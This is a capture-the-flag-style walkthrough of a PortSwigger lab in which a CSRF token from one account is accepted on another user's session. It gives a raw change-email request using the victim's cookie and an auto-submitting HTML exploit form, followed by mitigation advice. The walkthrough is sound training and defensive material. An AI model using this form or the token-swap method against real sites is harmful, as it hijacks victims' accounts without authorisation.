# 🪪 04 Lab: CSRF Where Token Is Not Tied to User Session

> **Lab URL:** [PortSwigger Web Security Academy](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-not-tied-to-user-session)
> **Category:** Cross-site request forgery (CSRF)
> **Difficulty:** 🟡 Practitioner
> **Status:** ✅ Solved

---

## 📋 Lab Description

This lab's email change function validates its CSRF token correctly — a request with a tampered, missing, or expired token is rejected. The flaw is **where** that token comes from: the server maintains a global pool of valid, issued tokens and simply checks whether the submitted token exists anywhere in that pool, rather than checking that it belongs to the **specific session** making the request.

This means an attacker can obtain a perfectly valid CSRF token using an account they control (even a brand-new, unrelated session, logged in in a private/incognito window), and that same token will be accepted on a request sent using a **completely different victim's session cookie**.

To solve the lab, change the viewer's email address using a CSRF attack with a token obtained from a session other than the victim's.

> **Scope:** This walkthrough is for the intentionally vulnerable PortSwigger training lab only. Do not test these techniques against systems you do not own or have explicit authorization to test.

---

## 🔍 Reconnaissance

### Step 1: Obtain a valid token from an unrelated session

Open a private/incognito browser window and log in there as a second account. The **My Account** page's change-email form includes a valid, freshly-issued CSRF token in a hidden field:

```html
<input required type="hidden" name="csrf" value="Y3wBxymKrVEV8cPlSMvJBI1R05Yrce9s">
```
<img width="2560" height="1252" alt="Screenshot_2026-12-09_15_14_01" src="https://github.com/user-attachments/assets/40bc724d-df2c-47cd-9fce-42a2f5108ad6" />



### Step 2: Use that token with a different session's cookie

Submit the change-email request in Burp, using the **victim's** session cookie but the token obtained in Step 1:

```
POST /my-account/change-email HTTP/2
Cookie: session=W3F5da2XT8NRfFTaAjQT2NIgZH9lh41q
Content-Type: application/x-www-form-urlencoded

email=popup1%40doxy.com&csrf=Y3wBxymKrVEV8cPlSMvJBI1R05Yrce9s
```

The server accepts it:

```
HTTP/2 302 Found
Location: /my-account?id=wiener
```

This confirms the vulnerability: the token is valid globally, not scoped to the session that submitted the request.

<img width="2560" height="1252" alt="Screenshot_2026-12-09_15_14_34" src="https://github.com/user-attachments/assets/002162aa-5e8e-4743-bc48-d7423c26bcfa" />


### Step 3: Confirm the change took effect

Reloading the account page confirms the email was updated, and a new token has been issued for the next request:

<img width="2560" height="1252" alt="Screenshot_2026-12-09_15_15_13" src="https://github.com/user-attachments/assets/6f79be79-aab4-4bf5-a682-e0ace0bef304" />


---

## 🚀 Exploitation

### Step 4: Obtain a fresh token for the final exploit

Since each token is typically single-use, grab another fresh, valid token from the private/incognito session just before building the real exploit:

<img width="2560" height="1252" alt="Screenshot_2026-12-09_15_18_55" src="https://github.com/user-attachments/assets/071b670e-5f61-4854-bf96-7ec75c6434fa" />


### Step 5: Build and deliver the exploit

Build a CSRF PoC form containing the attacker's own hidden email value and the freshly obtained token (not tied to the victim's session at all):

```html
<form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="test@gmail.com" />
    <input type="hidden" name="csrf" value="Jn0nBw8V0loQ1tcEwb8vXXOmt716Bua1" />
</form>
<script>
    document.forms[0].submit();
</script>
```

Hosting this on the exploit server and delivering it to the victim changes their email without ever needing their own token, and the lab banner flips to **Solved**.

<img width="2560" height="1252" alt="Screenshot_2026-12-09_15_19_18" src="https://github.com/user-attachments/assets/5bb820b9-2e71-4a60-9e9d-35b0ad9ab3bf" />

### Step 6: Confirm the attack succeeded

The victim's account page confirms the email was changed and the lab is marked as solved

---

## 🔄 Attack Flow Summary

| Step | Action | Expected result |
|---|---|---|
| 1 | Log in as a second, unrelated account (e.g. in a private window) and view its valid csrf token | A legitimately issued token is obtained |
| 2 | Submit the change-email request using the victim's cookie but the token from Step 1 | Accepted: `302 Found`, email changed |
| 3 | Reload the account page | Confirms the change and a new token is issued |
| 4–5 | Grab a fresh token and host a form containing it + the attacker's email on the exploit server | Delivered to the victim |
| 6 | Victim's email changes with no interaction needed with their own token | Lab marked as solved |

---

## 🧠 Key Takeaways

### 1. Root cause

The CSRF token is validated against a global list of "tokens that have been legitimately issued," rather than being cryptographically or logically bound to the session that requested it. This defeats the entire purpose of a CSRF token: it's meant to prove the request came from a page the victim's own browser rendered during their own session, not merely that *some* token was issued by the server at some point.

### 2. Impact

An attacker can generate a perfectly valid token for themselves (trivially, by just visiting the page), embed it in a CSRF exploit, and use it against any other logged-in victim, completely defeating the protection. This is functionally equivalent to having no CSRF protection at all, just with extra steps.

### 3. Mitigation strategies

| Defense | Recommendation |
|---|---|
| **Bind the token to the session** | Store the CSRF token as part of the user's server-side session data, and validate that the submitted token matches the one issued for *that specific session* — not just that it exists somewhere. |
| **Use the synchronizer token pattern correctly** | A proper CSRF token implementation ties the token to the session (or to a signed, session-derived value), so tokens from other sessions are inherently rejected. |
| **Don't rely on a shared/global token pool** | Avoid any implementation where tokens are validated against a central store without reference to which user/session they were issued to. |
| **Use `SameSite` cookies as defense-in-depth** | `SameSite=Lax` or `Strict` reduces the attack surface further, independent of the token implementation's correctness. |
| **Test with a token from a second account** | Security testing should always include this exact scenario — grab a valid token from one account, try to use it against another. |

---

## 📚 References

- [PortSwigger — Cross-site request forgery (CSRF)](https://portswigger.net/web-security/csrf)
- [PortSwigger — CSRF where token is not tied to user session (lab)](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-not-tied-to-user-session)
- [OWASP — Cross-Site Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)

---

## 📸 Screenshots

All screenshots:

1. `01-private-session-token.png` — a valid csrf token obtained from an unrelated, private-browsing session
2. `02-burp-token-from-other-session-success.png` — the request succeeding with 302, using a token from a different session
3. `03-burp-confirm-email-updated.png` — confirmation of the email change, with a newly issued token
4. `04-private-session-fresh-token.png` — a fresh token obtained for the final exploit
5. `05-exploit-server-solved.png` — the exploit server's crafted form with the foreign token, lab marked as solved

> 📝 **Author:** Saber Hasan Swoyon
> 📅 **Date solved:** 2026-12-09
